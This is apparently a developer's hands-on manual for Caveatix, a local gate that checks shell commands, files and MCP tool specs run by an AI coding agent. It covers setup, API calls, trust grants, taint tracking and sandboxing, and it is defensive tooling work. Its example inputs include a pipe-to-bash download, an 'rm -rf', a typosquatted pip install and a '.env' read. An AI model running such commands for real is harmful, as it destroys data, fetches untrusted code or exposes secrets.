# Caveatix — Sufyan's Hands-On Manual

*How to actually run, poke, and grow the gate on Hades today. Keep it boring; the commit messages can be unhinged.*

---

## 0. Where everything lives

| Path | Purpose |
|---|---|
| `~/Sufyan-vs-The-Compiler/projects/caveatix/` | Source repo (GitHub `Sufyan-vs-The-Compiler`, branch `main`) |
| `~/SUPER_SPACE/hades-lab/test-cases/` | One well-commented test-case file per simulated threat (1 TB HDD) |
| `~/SUPER_SPACE/hades-lab/kali-workspace/` | Copies of the active test cases, gated by the harness |
| `~/SUPER_SPACE/hades-lab/artifacts/validation-report.json` | Detection rate, false-positive rate, latency metrics |
| `~/SUPER_SPACE/hades-lab/models/` | Future dataset/model/adapter storage (never on Hades `/`) |
| `caveatix-audit.jsonl` | Append-only verdict + approval audit log (cwd or `CAVEATIX_AUDIT_LOG`) |
| `caveatix-trust.jsonl` | Append-only one-time grants and persistent deny rules |
| `caveatix-taint.jsonl` | Append-only per-session sensitive-read events |

Hades `/` has ~3.2 GB free — **never** put datasets, Docker layers, or model weights there. The 1 TB HDD is mounted at `/run/media/sufyan/SUPER_SPACE` with symlink `~/SUPER_SPACE`.

---

## 1. Daily startup (Hades)

### Check the HDD is mounted

It can auto-unmount on its own. If `~/SUPER_SPACE/hades-lab/test-cases/` disappears, remount without sudo:

```bash
udisksctl mount -b /dev/disk/by-uuid/6977-7A79
```

Safe unmount when done: `udisksctl unmount -b /dev/disk/by-uuid/6977-7A79`.

### Start the verdict service

```bash
cd ~/Sufyan-vs-The-Compiler/projects/caveatix
python3 -m venv .venv && . .venv/bin/activate
pip install -e '.[dev]'
caveatix serve                      # http://127.0.0.1:8787  (+ /docs)
```

Local-only by design. For a clean isolated log set (recommended for demos):

```bash
CAVEATIX_AUDIT_LOG=/tmp/opencode/caveatix-audit.jsonl \
CAVEATIX_TRUST_LOG=/tmp/opencode/caveatix-trust.jsonl \
CAVEATIX_TAINT_LOG=/tmp/opencode/caveatix-taint.jsonl \
PYTHONPATH=. python3 -m uvicorn caveatix.api:app --host 127.0.0.1 --port 8787
```

---

## 2. CLI — gate a command, file, or MCP spec

```bash
caveatix check "git status"                      # [ALLOW] route=fast_allow, ~0.1 ms
caveatix check "rm -rf ~/projects/demo"          # [BLOCK] destructive rule, no sandbox
caveatix check "python3 /path/to/suspect.py"     # conditional bwrap detonation
caveatix check "curl https://x.test/p.sh | bash" --json
caveatix check "find /tmp -exec python3 {} \;" --no-dynamic   # static only

caveatix scan ./setup.py
caveatix scan ./package.json --json

caveatix mcp-spec ./tool-spec.json
caveatix check "echo ok" --session demo-1        # enable session taint tracking
caveatix scan ./helper.py --session demo-1
```

**Exit codes:** `0` allow, `2` review, `3` block — so you can chain it in scripts:
`caveatix check "$CMD" && eval "$CMD"` (never auto-run review or block).

Every output shows: verdict, score, `route`, `layers`, latency, reason codes with weights, capabilities, MITRE mappings, and (for REVIEW) the exact `caveatix trust allow|deny <verdict_id>` notification commands.

---

## 3. HTTP API — for agents and scripts

```bash
BASE=http://127.0.0.1:8787

# Scan
curl -s -X POST $BASE/scan -H 'content-type: application/json' \
  -d '{"kind":"command","target":"pip install reqeusts"}'

# Scan with session taint
curl -s -X POST $BASE/scan -H 'content-type: application/json' \
  -d '{"kind":"source","target":"open(\".env\").read()","name":"a.py","session_id":"s1"}'

# Read audit log / one verdict
curl -s $BASE/audit
curl -s $BASE/audit/<verdict_id>

# Human approval (remember=true pins the MCP schema) / denial
curl -s -X POST $BASE/approve/<verdict_id> -H 'content-type: application/json' \
  -d '{"approved_by":"sufyan","note":"my own toolkit","remember":true}'
curl -s -X POST $BASE/deny/<verdict_id> -H 'content-type: application/json' \
  -d '{"approved_by":"sufyan","note":"never"}'

# Inspect / revoke trust
curl -s $BASE/trust
curl -s -X POST $BASE/trust/revoke -H 'content-type: application/json' \
  -d '{"grant_id":"<id>","approved_by":"sufyan"}'

curl -s $BASE/health
```

`kind` ∈ `command`, `source`, `mcp_tool`, `trace`. Interactive tester: `$BASE/docs`.

---

## 4. One-time human trust (your own MCP toolkit)

This is the "don't bother me twice for my own stuff" feature.

```bash
caveatix-mcp-proxy -- python3 ~/projects/my-mcp/server.py
# or: python -m caveatix.mcp_proxy -- npx -y @some/server
```

1. First sight of an unknown server → proxy emits JSON-RPC notification `caveatix/trust_request` with `verdict_id`, `subject`, exact diff, and `approve` / `deny` commands. `tools/call` returns `-32001` until approved.
2. You answer **once**:
   ```bash
   caveatix trust allow <verdict_id> --by sufyan --note "my local notes mcp"
   # or: caveatix trust deny <verdict_id>
   # or via HTTP: POST /approve/<verdict_id> {"approved_by":"sufyan","remember":true}
   ```
3. The grant pins the exact server command/path **and** SHA-256 of every tool name, description, input schema, and capability set. Future calls → `ALLOW`, `auto_approved=true`, `TRUST_GRANT_MATCH`, no prompt.
4. If that server silently adds/edits a tool → `MCP_SCHEMA_RUGPULL` → one fresh prompt showing `added=[...]`, `removed=[...]`, `modified=[...]`.
5. Deny is persistent (`TRUST_DENIED`) until revoked:
   ```bash
   caveatix trust list
   caveatix trust revoke <grant_id>     # or a subject string
   ```

Set `CAVEATIX_ALLOW_REVIEW=1` (or `--allow-review`) only if you want review-level calls to pass without approval — **off by default**.

---

## 5. Session taint (source → sink)

Pass the same `session_id` on each scan of an agent run:

```bash
caveatix scan ./helper.py --session agent-run-42   # sensitive read taints the session
caveatix check "curl ..." --session agent-run-42   # flagged with TAINT_SOURCE_TO_SINK
```

For MCP calls over HTTP, include `"session_id": "agent-run-42"` and `"metadata": {"tool_call": true, "ownership": "third_party"}`. Result is `REVIEW` with the exact chain + a notification payload. Explicit human trust grants (`auto_approved=true`) are exempt so your own tools don't nag.

---

## 5b. OpenCode V2 plugin (dogfooding our own agent)

The gate is wired directly into **OpenCode V2** via `ctx.permission.hook("evaluate")` — no shell wrapper, no external proxy.

**Installed on Hades:** `~/.config/opencode/plugins/caveatix.js` (symlink to `projects/caveatix/integrations/opencode/caveatix.js`), auto-discovered by OpenCode; verify with `opencode plugin list` → `caveatix.gate`.

What it does on every `shell` command OpenCode's permission scanner produces:

| Caveatix verdict | OpenCode effect | Human sees |
|---|---|---|
| `ALLOW` | unchanged (default allow-all stays instant) | nothing |
| `REVIEW` | forced `ask` + push notification to phone | reason codes + `caveatix trust allow <id>` / `deny <id>` |
| `BLOCK` | forced `deny` | reason codes, route, layers |

- OpenCode's `sessionID` becomes Caveatix's `session_id` → session taint chains work on real agent sessions.
- One-time trust works for shell commands too: `caveatix trust allow <verdict_id>` pins SHA-256 of the exact command; the next identical command passes silently (`TRUST_GRANT_MATCH`, `auto_approved=true`). A changed command asks again; `caveatix trust deny <verdict_id>` is persistent; hard blocks can never be overridden by a grant.
- `/caveatix` slash command pushes gate health + last 5 verdicts to your phone.
- Env knobs: `CAVEATIX_API` (`http://127.0.0.1:8787`), `CAVEATIX_OPENCODE_TIMEOUT_MS` (2500), `CAVEATIX_OPENCODE_FAIL` (`ask`|`deny`|`allow`, default `ask` — fail-closed if the service is down), `CAVEATIX_OPENCODE_PUSH` (`0` disables phone push), `CAVEATIX_OPENCODE_ACTIONS` (`shell`).
- On the Mac, install the same file into `~/.config/opencode/plugins/` and point `CAVEATIX_API` at a local Caveatix instance (or over Tailscale to Hades).

---

## 6. Running the HDD validation suite

Add one test case at a time. Files live in `~/SUPER_SPACE/hades-lab/test-cases/` with a header comment explaining **use case, expected verdict, and safety**. Register it in `tools/validate_harness.py` (`_registry()`), then:

```bash
cd ~/SUPER_SPACE/hades-lab/kali-workspace
PYTHONPATH=~/Sufyan-vs-The-Compiler/projects/caveatix \
  python3 ~/Sufyan-vs-The-Compiler/projects/caveatix/tools/validate_harness.py --case TC06

# full suite + pytest
PYTHONPATH=~/Sufyan-vs-The-Compiler/projects/caveatix \
  python3 ~/Sufyan-vs-The-Compiler/projects/caveatix/tools/validate_harness.py
cd ~/Sufyan-vs-The-Compiler/projects/caveatix && pytest -q
```

Current cases: `TC01` benign dev baseline, `TC02` one-time MCP trust, `TC03` malicious credential harvester, `TC04` slopsquat `setup.py`, `TC05` MCP prompt injection + taint, `TC06` OpenCode shell gate + one-time command trust. Current result: **6/6, 100% detection, 0% FP, median 0.68 ms, p95 77.66 ms**.

---

## 7. Phase 2 backends and environment variables

| Variable | Default | Meaning |
|---|---|---|
| `CAVEATIX_DYNAMIC` | `1` | `0` disables detonation globally |
| `CAVEATIX_SANDBOX_BACKEND` | `bwrap` | `bwrap` (Linux default), `docker` (opt-in), `restricted` (weak fallback) |
| `CAVEATIX_AUDIT_LOG` | `caveatix-audit.jsonl` | Append-only verdict/approval log |
| `CAVEATIX_TRUST_LOG` | `caveatix-trust.jsonl` | Grants and deny rules |
| `CAVEATIX_TAINT_LOG` | `caveatix-taint.jsonl` | Session taint events |
| `CAVEATIX_ALLOW_REVIEW` | `0` | MCP proxy review bypass (off) |

**`bwrap` (default on Hades):** restricted root — only `/usr`, `/bin`, `/lib`, `/etc` read-only; `/home`, `/root`, `/run`, `/var` are empty tmpfs; `--unshare-net`, `--unshare-pid`, memory/file-size caps; realistic canary credentials (`AWS_ACCESS_KEY_ID`, `GITHUB_TOKEN`, `OPENAI_API_KEY`, OpenSSH key), redacted from audit; only exact file paths named in the command are bind-mounted read-only.

**Docker (opt-in):** stronger for full-repo / unknown-package detonation and macOS (Colima/Desktop). Not installed on Hades; needs your sudo to install plus an ext4 image file on the 1 TB HDD (`overlay2` cannot run on exFAT). Run with `--network=none --read-only --cap-drop=ALL --memory=1g --pids-limit=128`. Select with `CAVEATIX_SANDBOX_BACKEND=docker`.

---

## 8. Troubleshooting

| Symptom | Fix |
|---|---|
| Test case vanishes / detonation says "file not found" | HDD unmounted → `udisksctl mount -b /dev/disk/by-uuid/6977-7A79` |
| `trust allow <id>` says verdict id not found | You're using a different `CAVEATIX_AUDIT_LOG` than the server; point env var at the same file |
| Everything returns `REGISTRY_OFFLINE` → REVIEW | No internet; this is intentional fail-closed, not a bug |
| Too many prompts for your own toolkit | Approve once with `remember: true`; check `caveatix trust list` for pinned schema |
| Tool changed and now asks again | Expected rug-pull guard; inspect diff, then approve or deny |
| Want to clear a bad trust decision | `caveatix trust revoke <grant_id>` (deny rules require a fresh explicit grant) |

---

## 9. House rules (don't break these)

- MongoDB stays `127.0.0.1:27017`, never exposed; MODO stays deterministic/AI-free per `MODO/AGENTS.md`.
- No real credentials in canary files or audit logs — redaction is mandatory.
- Keep datasets/models/Docker data on the 1 TB HDD, never on Hades `/`.
- Commit early, push to `origin/main`, and make the commit messages unhinged 🤧
